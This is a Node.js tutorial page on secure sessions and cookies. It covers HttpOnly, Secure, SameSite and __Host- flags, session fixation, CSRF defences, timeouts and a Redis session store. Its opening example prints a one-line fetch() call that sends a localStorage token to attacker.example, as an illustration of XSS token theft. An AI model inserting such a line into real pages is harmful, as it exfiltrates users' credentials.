---
title: Sessions and cookies
summary: >-
  Keeping users logged in safely: session cookies and their flags
  (HttpOnly, Secure, SameSite, __Host-), session fixation, CSRF and
  how SameSite and tokens stop it, XSS stealing tokens from
  localStorage, expiry and revocation, and storing sessions in Redis.
status: published
updated: '2026-12-06'
level: intermediate
---

# Sessions and cookies

A single-page app stores its JWT in `localStorage` and sends it in an `Authorization` header. One day a third-party analytics script the site loads is compromised, and it runs this on every page:

```js
fetch("https://attacker.example/c?t=" + localStorage.getItem("token"));
```

Every logged-in visitor's token is sent to the attacker, who can use each one until it expires, from anywhere. Logging out doesn't help: the server has nothing to revoke.

Any script on your page can read `localStorage`. A cookie set with **`HttpOnly`** can't be read by JavaScript at all; the browser just attaches it to requests. Pair that with a server-side session that can be deleted, and a stolen-token incident becomes much harder to cause and possible to stop. XSS is still a serious bug, but it no longer leaks long-lived credentials ([security practices](/learn/nodejs/security-best-practices)).

## A secure session cookie

```text
Set-Cookie: __Host-sid=k3J9…; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=86400
```

| Attribute | Does |
|---|---|
| `HttpOnly` | Hidden from JavaScript |
| `Secure` | Sent only over HTTPS |
| `SameSite=Lax` | Not sent on cross-site requests, except top-level navigations with GET |
| `__Host-` prefix | The browser enforces `Secure`, `Path=/` and no `Domain`, so a subdomain can't overwrite it |
| `Max-Age` / `Expires` | Lifetime; omit for a cookie that ends with the browser session |

The session ID itself must be long and random (at least 128 bits, from `crypto.randomBytes`), and should map to session data on the server: user ID, creation time, last activity, maybe the device.

## Session fixation

If the session ID stays the same before and after login, an attacker who planted a known ID in a victim's browser (through a subdomain, or a login link) is logged in as the victim once they sign in. **Issue a new session ID at login** and on any privilege change, and delete the old one. With `express-session`, that's `req.session.regenerate()`.

## CSRF

![Sequence diagram: a logged-in user visits an evil site whose hidden form posts to the bank's transfer endpoint; the browser would attach the bank session cookie, but with SameSite=Lax or a CSRF token check the request is rejected](/diagrams/nodejs/session-security.svg)

Cookies are sent automatically, which is what **cross-site request forgery** abuses: a page on another site submits a form to `https://bank.example/transfer`, and the browser attaches the victim's session cookie.

Defences, in layers:

1. **`SameSite=Lax`** (the default in modern browsers when not specified) blocks cookies on cross-site POSTs, which stops classic CSRF.
2. **Don't change state on GET**, since Lax still sends cookies on top-level GET navigations.
3. **Check `Origin`** (or the `Sec-Fetch-Site` header) on state-changing requests and reject other origins.
4. **CSRF tokens** for extra assurance: a random value tied to the session, sent in a form field or header and verified by the server.

APIs that only accept `Authorization` headers aren't vulnerable to CSRF, because browsers don't add those automatically; their risk is XSS instead.

## Expiry and revocation

- **Idle timeout**: end sessions after inactivity (minutes for banking, days for social apps).
- **Absolute timeout**: end every session after a maximum age, regardless of activity.
- **Revocation**: delete server-side sessions on logout, password change and "sign out everywhere"; show users their active sessions.
- **Re-authenticate** for sensitive actions (changing email, payment details) even inside a valid session.

## Where sessions live

The default in-memory store in `express-session` loses every session on restart and doesn't work with several instances. Use Redis or the database:

```js
import session from "express-session";
import { RedisStore } from "connect-redis";

app.set("trust proxy", 1); // behind a TLS-terminating proxy, so Secure cookies work
app.use(session({
  store: new RedisStore({ client: redis }),
  name: "__Host-sid",
  secret: process.env.SESSION_SECRET,
  resave: false,
  saveUninitialized: false,
  cookie: { httpOnly: true, secure: true, sameSite: "lax", maxAge: 86_400_000 },
}));
```

Session data in Redis expires with the cookie's lifetime ([Redis](/learn/nodejs/redis-caching)).

## Single-page apps

A common, safe setup: the SPA and its API share a site (`app.example.com` and `api.example.com`, or a path), and the API uses an `HttpOnly` session cookie. When a separate auth server issues tokens, a **backend-for-frontend** (a small server owned by the SPA) holds the tokens and gives the browser only a session cookie.

## Questions interviewers ask

- **Why not store tokens in `localStorage`?** Any script on the page, including injected ones, can read it.
- **What do `HttpOnly`, `Secure` and `SameSite` do?** Hide the cookie from JavaScript, send it only over HTTPS, and restrict cross-site sending.
- **What is session fixation, and how do you prevent it?** Reusing a session ID planted before login; issue a new ID at login.
- **What is CSRF?** Another site making the browser send an authenticated request; prevent it with SameSite, Origin checks and tokens.
- **Why are header-based APIs immune to CSRF?** Browsers don't attach `Authorization` headers automatically.
- **Why not use the default in-memory session store?** It's lost on restart and can't be shared across instances.
- **What does the `__Host-` prefix guarantee?** The cookie is Secure, host-only and path `/`, so subdomains can't override it.
